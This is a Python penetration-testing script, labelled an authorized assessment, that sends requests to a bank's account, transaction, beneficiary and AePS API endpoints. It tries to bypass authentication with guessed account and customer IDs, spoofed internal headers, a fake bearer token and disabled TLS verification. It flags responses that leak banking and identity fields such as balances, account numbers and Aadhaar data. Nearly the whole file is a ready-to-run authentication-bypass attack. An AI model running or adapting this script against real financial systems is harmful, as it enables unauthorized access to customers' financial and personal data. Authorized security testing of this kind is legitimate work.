#!/usr/bin/env python3
"""Endpoint Bypass Testing - 400 vs 401 endpoints - Authorized Assessment"""
import requests, urllib3, time, json
from datetime import datetime
urllib3.disable_warnings()

BASE = "https://bcbf.vulnerable.bank.in"
EVD = "evidence/29_endpoint_bypass.txt"
BANKING_KW = ["accountNo","balance","txnAmount","transactionId","customerName",
              "beneficiary","ifsc","amount","mobileNo","aadhar","charges","kycStatus"]

TESTS = [
    ("GET","/bcbf_app/bc/account-details",{"accountNo":"1","customerId":"1"},"basic IDs"),
    ("GET","/bcbf_app/bc/account-details",{"accountNo":"100005","customerId":"100005"},"realistic IDs"),
    ("GET","/bcbf_app/bc/txn-list",{"customerId":"1","accountNo":"1"},"txn list basic"),
    ("GET","/bcbf_app/bc/txn-list",{"customerId":"100005"},"txn list 100005"),
    ("GET","/bcbf_app/bc/calc-charges",{"amount":"100","txnType":"NEFT"},"calc charges NEFT"),
    ("GET","/bcbf_app/bc/calc-charges",{"amount":"1000"},"calc charges 1000"),
    ("GET","/bcbf_app/bc/account-open-list",{"brCode":"001"},"account open list"),
    ("GET","/bcbf_app/bc/account-open-list",{},"account open no params"),
    ("GET","/bcbf_app/aeps/get-txn-list",{"customerId":"1"},"aeps txn list"),
    ("GET","/bcbf_app/aeps/get-txn-list",{"agentCode":"001"},"aeps agent txn"),
    ("GET","/bcbf_app/aeps/get-bc-txn",{"customerId":"1"},"aeps bc txn"),
    ("GET","/bcbf_app/aeps/get-txn-flag",{"customerId":"1"},"aeps txn flag"),
    ("GET","/bcbf_app/bc/list-beneficiaries-bc",{"customerId":"1","accountNo":"1"},"beneficiaries"),
]

HEADERS = [
    ("no_headers", {}),
    ("spoofed_internal", {"X-Real-IP":"0.0.0.0","X-channel":"M","X-Mobile-Version":"1000","X-Mobile-Platform":"android"}),
    ("fake_bearer", {"Authorization":"Bearer test123"}),
    ("json_content", {"Content-Type":"application/json"}),
]

lines = []
def log(m): lines.append(m); print(m)

log("="*80)
log("EVIDENCE #29 - ENDPOINT BYPASS TESTING (400 vs 401)")
log("="*80)
log(f"Date: {datetime.now().isoformat()}")
log(f"Target: {BASE}")
log(f"Tests: {len(TESTS)} endpoints x {len(HEADERS)} header sets = {len(TESTS)*len(HEADERS)} requests")
log("")

sess = requests.Session()
sess.verify = False
interesting = []
critical = []
total = 0

for method, path, params, desc in TESTS:
    log(f"\n{'='*60}")
    log(f"[{method}] {path} - {desc}")
    log(f"  Params: {params}")
    log(f"{'='*60}")

    for hname, hdrs in HEADERS:
        total += 1
        url = f"{BASE}{path}"
        try:
            r = sess.get(url, params=params or None, headers=hdrs, timeout=15)
            body = r.text[:500].replace("\n"," ")

            # Classify
            flags = []
            if r.status_code not in {400,401,403,404,500,502,503}:
                flags.append("NON-ERROR-STATUS")
            if r.status_code == 200:
                flags.append("HTTP-200")
            try:
                j = json.loads(r.text)
                jstr = json.dumps(j).lower()
                found = [k for k in BANKING_KW if k.lower() in jstr]
                if found and r.status_code == 200:
                    flags.append(f"BANKING-DATA:{found}")
                    critical.append(f"CRITICAL: {path} [{hname}] -> {found}")
            except: pass

            tag = "NORMAL"
            if "BANKING-DATA" in str(flags): tag = "CRITICAL"
            elif flags: tag = "INTERESTING"

            if tag != "NORMAL":
                interesting.append(f"  [{tag}] {path} [{hname}] -> HTTP {r.status_code} {body[:200]}")

            marker = f" *** {tag} ***" if tag != "NORMAL" else ""
            log(f"  [{hname}] HTTP {r.status_code}{marker}")
            log(f"    Body: {body[:300]}")
        except Exception as e:
            log(f"  [{hname}] ERROR: {str(e)[:100]}")
        time.sleep(0.5)

log("\n" + "="*80)
log("SUMMARY")
log("="*80)
log(f"Total requests: {total}")
log(f"Critical: {len(critical)}")
log(f"Interesting: {len(interesting)}")
if critical:
    log("\nCRITICAL:")
    for c in critical: log(c)
if interesting:
    log("\nINTERESTING:")
    for i in interesting: log(i)
if not critical and not interesting:
    log("\nAll endpoints returned expected error codes. No bypass achieved.")
log("="*80)

with open(EVD,"w") as f:
    f.write("\n".join(lines))
print(f"\n[+] Saved to {EVD}")
